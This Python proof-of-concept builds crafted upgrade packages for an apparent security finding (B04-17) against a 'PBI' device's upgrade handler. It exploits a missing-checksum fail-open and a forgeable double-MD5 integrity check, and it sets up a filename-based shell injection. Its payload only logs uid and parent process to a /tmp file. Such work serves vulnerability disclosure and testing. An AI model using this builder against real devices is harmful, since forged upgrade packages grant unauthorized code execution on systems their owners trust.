#!/usr/bin/env python3
"""Build crafted PBI .upg upgrade packages for the B04-17 PoC (container writer only).

usage: python3 mk_poc_upg.py <out_dir>

Container layout accepted by UpgradeFileDecodeUtils.decodeFiles (all ints LE):
  [u32 ver_len][version][u32 count]  then count x
  [u8 type][u32 dir_len][dir][u32 name_len][name][u64 size][data]   type 0=dir, 1=file

The uploaded item must be larger than maxInMemorySize (10240, 6000V-servlet.xml),
otherwise commons-fileupload keeps it in memory and getInputStream() is not a
FileInputStream (decodeFiles does an unchecked checkcast). The PoC upgrade.sh is
therefore padded with comment lines to 16 KiB; it is the only hashed file, so the
device-side value is order-independent and can be computed here.
That value is NOT md5(file): generateMD5File() ends with
DigestUtils.md5Hex(md.digest()), i.e. a second MD5 over the 16-byte digest, so the
expected "md5" entry is hex(md5(md5(file).digest())).
"""
import hashlib
import struct
import sys
from pathlib import Path

out = Path(sys.argv[1])
out.mkdir(parents=True, exist_ok=True)

POC_SH = r'''#!/bin/sh
# B04-17 PoC marker script - proof of code execution only, changes nothing else.
T="{target}"
{{
  echo "PBI-POC {label}: upgrade.sh executed"
  echo "date: $(date)"
  echo "euid: $(id -u)  user: $(id -un)"
  echo "script: $0"
  ppid=$(awk '/^PPid:/ {{print $2}}' /proc/$$/status)
  echo "parent: $(tr '\0' ' ' </proc/$ppid/cmdline)"
  echo "parent uid: $(awk '/^Uid:/ {{print $2}}' /proc/$ppid/status)"
}} > "$T" 2>&1
echo "PBI-POC {label}: upgrade.sh ran as uid $(id -u) -> $T"
exit 0
'''


def pad(script, size=16384):
    data = script.encode()
    line = '# padding: the package must exceed the 10240-byte in-memory threshold of the multipart resolver\n'
    while len(data) + len(line) < size:
        data += line.encode()
    return data


def build(version, entries):
    vb = version.encode()
    outb = bytearray(struct.pack('<I', len(vb)) + vb + struct.pack('<I', len(entries)))
    for typ, d, name, data in entries:
        db, nb = d.encode(), name.encode()
        outb += struct.pack('<B', typ) + struct.pack('<I', len(db)) + db
        outb += struct.pack('<I', len(nb)) + nb + struct.pack('<Q', len(data)) + data
    return bytes(outb)


def write(name, version, entries):
    blob = build(version, entries)
    (out / name).write_bytes(blob)
    print('%-18s version=%-7s %6d bytes  entries=%s' % (
        name, version, len(blob), ', '.join('%s(%d)' % (n, len(d)) for _, _, n, d in entries)))
    return blob


benign = pad('#!/bin/sh\n# never executed in the PoC (the injected filename is the payload)\nexit 0\n')
s1 = pad(POC_SH.format(target='/tmp/pbi_evil.txt', label='NO-MD5'))
s2 = pad(POC_SH.format(target='/tmp/pbi_evil2.txt', label='FORGED-MD5'))
s3 = pad(POC_SH.format(target='/tmp/pbi_evil3.txt', label='BAD-MD5'))

# A: content irrelevant - the multipart *filename* carries the shell metacharacters
write('A_inject.upg', '9.9.9', [(1, '', 'upgrade.sh', benign)])
write('A2_inject.upg', '9.9.8', [(1, '', 'upgrade.sh', benign)])
# B: no "md5" entry at all -> uploadFile() skips the integrity check (fail-open)
write('B_nomd5.upg', '9.9.10', [(1, '', 'upgrade.sh', s1)])
def device_md5(*blobs):
    """What UpgradeFileDecodeUtils.generateMD5File() stores in UpgradeInfo.md5."""
    m = hashlib.md5()
    for b in blobs:
        m.update(b)
    return hashlib.md5(m.digest()).hexdigest()


# C: attacker-computed checksum of the only hashed file -> passes MessageDigest.isEqual
write('C_forged_md5.upg', '9.9.11', [(1, '', 'upgrade.sh', s2), (1, '', 'md5', device_md5(s2).encode())])
# D (control): wrong md5 -> "MD5 checkout failure"
write('D_bad_md5.upg', '9.9.12', [(1, '', 'upgrade.sh', s3), (1, '', 'md5', b'0' * 32)])
